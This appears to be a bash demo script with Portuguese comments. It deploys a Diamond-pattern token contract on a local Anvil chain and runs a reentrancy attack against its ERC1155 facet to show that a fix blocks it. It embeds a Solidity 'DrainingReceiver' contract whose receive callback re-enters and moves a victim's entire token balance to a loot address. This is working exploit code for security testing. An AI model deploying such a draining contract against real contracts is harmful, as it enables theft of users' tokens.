#!/bin/bash
# @author VJR <vjr.joseroberto@gmail.com>
set -e

ANVIL_PID=""
cleanup() { [ -n "$ANVIL_PID" ] && kill $ANVIL_PID 2>/dev/null; }
trap cleanup EXIT

echo "=== Iniciando Anvil ==="
anvil > /dev/null 2>&1 &
ANVIL_PID=$!
sleep 2

RPC="http://localhost:8545"
PK="0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80"
FROM="0xf39Fd6e51aad88F6F4ce6aB8827279cffFb92266"

echo ""
echo "=== 1. Deploy do Diamond ==="
DEPLOY_OUT=$(forge script script/Deploy.s.sol --tc Deploy --rpc-url $RPC --private-key $PK --broadcast --silent 2>/dev/null)
DIAMOND=$(echo "$DEPLOY_OUT" | grep "Diamond\s*:" | awk '{print $NF}')
echo "Diamond: $DIAMOND"

echo ""
echo "=== 2. Registrar asset ==="
# registerAsset selector: ee48c026
# Params: (name,symbol,uri,supplyCap,identityProfileId,complianceModules[],issuer,allowedCountries[])
# Calldata: function selector + abi-encode params
CAST_OUT=$(cast call $DIAMOND "nextTokenId()" --rpc-url $RPC)
NEXT_ID=$(cast --to-dec "$CAST_OUT")
echo "Proximo tokenId: $NEXT_ID"

# Register asset via AssetManagerFacet
# We need to call registerAsset through the diamond
# Let's use a simpler approach with a forge script
echo "Registering asset via forge script..."
cat > /tmp/reg-asset.s.sol << 'ENDSCRIPT'
// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;
import {Script, console2} from "forge-std/Script.sol";
import {Diamond} from "../src/Diamond.sol";
import {AssetManagerFacet} from "../src/facets/token/AssetManagerFacet.sol";
import {SupplyFacet} from "../src/facets/token/SupplyFacet.sol";
import {ERC1155Facet} from "../src/facets/token/ERC1155Facet.sol";
import {IAssetManager} from "../src/interfaces/token/IAssetManager.sol";
import {IERC1155Receiver} from "@openzeppelin/contracts/token/ERC1155/IERC1155Receiver.sol";

contract DrainingReceiver is IERC1155Receiver {
    ERC1155Facet diamond; address victim; address lootTo; uint256 tokenId; bool attackDone;
    constructor(address _diamond) { diamond = ERC1155Facet(_diamond); }
    function setAttack(address v, address l, uint256 t) external { victim = v; lootTo = l; tokenId = t; attackDone = false; }
    function onERC1155Received(address, address, uint256, uint256, bytes calldata) external returns (bytes4) {
        if (!attackDone) { attackDone = true; uint256 r = diamond.balanceOf(victim, tokenId); diamond.safeTransferFrom(victim, lootTo, tokenId, r, ""); }
        return IERC1155Receiver.onERC1155Received.selector;
    }
    function onERC1155BatchReceived(address, address, uint256[] calldata, uint256[] calldata, bytes calldata) external pure returns (bytes4) { return IERC1155Receiver.onERC1155BatchReceived.selector; }
    function supportsInterface(bytes4) external view returns (bool) { return true; }
}

contract StepByStep is Script {
    function run() external {
        address deployer = msg.sender;
        console2.log("deployer", deployer);
    }
}
ENDSCRIPT

echo ""
echo "=== 3. Executar ataque completo com script ==="
# Por padrao usa o ERC1155Facet CORRIGIDO (o ataque deve ser BLOQUEADO).
# Para ver o ataque funcionar no codigo original: VULNERABLE=true ./attack-demo.sh
forge script script/ReentrancyAttack.s.sol \
  --rpc-url $RPC \
  --private-key $PK \
  --broadcast -v \
  --tc ReentrancyAttack 2>&1 | grep -E "(SALDOS|>>>|!!!|Alice|Atacante|Drainer|Facet|BLOQUEADO)"

echo ""
echo "=== Demonstracao concluida! ==="
